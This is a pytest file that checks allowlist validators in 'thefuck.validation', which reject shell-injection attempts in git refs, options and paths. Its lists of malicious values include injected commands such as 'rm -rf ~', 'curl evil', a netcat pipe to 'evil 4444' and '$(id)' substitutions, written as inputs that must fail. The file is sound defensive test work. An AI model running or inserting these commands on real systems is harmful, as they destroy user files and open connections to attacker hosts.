# -*- coding: utf-8 -*-
"""C1: strict allowlist validation for tokens spliced from command output.

These tests pin the fail-closed contract of `thefuck.validation`: any value
carrying a shell metacharacter (including quotes) must be rejected, so the
calling rule can refuse to produce a suggestion (thebleep#2 injection class).
"""

import pytest

from thefuck.validation import is_safe_option, is_safe_path, is_safe_ref

BENIGN_REFS = [
    'master',
    'main',
    'feature/login',
    'release-1.2.3',
    'v1.0',
    'origin',
    'upstream',
    'user/fork/topic',
    'HEAD',
    'a',
    '0branch',
    'fix_#123'.replace('#', '_'),  # underscores allowed
]

MALICIOUS_VALUES = [
    "let's-push-this",          # single quote
    'master;touch PWNED',       # command separator
    'master && curl evil',      # chaining
    'main$(id)',                # command substitution
    'main`id`',                 # backtick substitution
    'master | nc evil 4444',    # pipe
    'master\nrm -rf ~',         # newline
    'master &',                 # background
    '-f',                       # leading dash (option injection)
    '--delete',
    'foo bar',                  # whitespace splitting
    'a{b}',                     # brace expansion
    'a<b',                      # redirect
    'a>b',
    'master~1',                 # ref syntax abuse
    'master^2',
    'a* ',
    'a?b',
    'a\\b',                     # backslash
    'master"quoted"',           # double quote
    '',                         # empty
    None,                       # not a string
    42,
]


class TestIsSafeRef:
    @pytest.mark.parametrize('value', BENIGN_REFS)
    def test_benign_refs_accepted(self, value):
        assert is_safe_ref(value)

    @pytest.mark.parametrize('value', MALICIOUS_VALUES)
    def test_malicious_values_rejected(self, value):
        assert not is_safe_ref(value)

    @pytest.mark.parametrize('value', [
        'master;touch PWNED',
        'main$(id)x',
        'main`id`',
        "let's",
        'foo"bar',
    ])
    def test_injection_payloads_never_pass(self, value):
        """Regression for the sec_01-03 benchmark cases: payloads that were
        previously spliced verbatim into suggestions must fail closed."""
        assert not is_safe_ref(value)

    def test_refspec_colon_is_rejected_by_is_safe_ref(self):
        # Refspecs (HEAD:branch) contain ':' which is_safe_ref rejects;
        # rules that need refspecs handle the colon explicitly.
        assert not is_safe_ref('HEAD:main')


class TestIsSafeOption:
    @pytest.mark.parametrize('value', [
        '--set-upstream',
        '-u',
        '--force-with-lease',
        '-x',
        '--quiet',
    ])
    def test_plain_options_accepted(self, value):
        assert is_safe_option(value)

    @pytest.mark.parametrize('value', [
        '--set-upstream; rm -rf ~',
        '-u`id`',
        '',
        None,
        '-;rm',
        '--foo bar',
    ])
    def test_injection_rejected(self, value):
        assert not is_safe_option(value)


class TestIsSafePath:
    @pytest.mark.parametrize('value', [
        'src/main.py',
        './relative/path',
        '/abs/path',
        '~/home/file',
        'my-file.txt',
    ])
    def test_plain_paths_accepted(self, value):
        assert is_safe_path(value)

    @pytest.mark.parametrize('value', [
        'file;rm -rf ~',
        'file$(id)',
        'file`id`',
        "it's",
        '',
        None,
    ])
    def test_injection_rejected(self, value):
        assert not is_safe_path(value)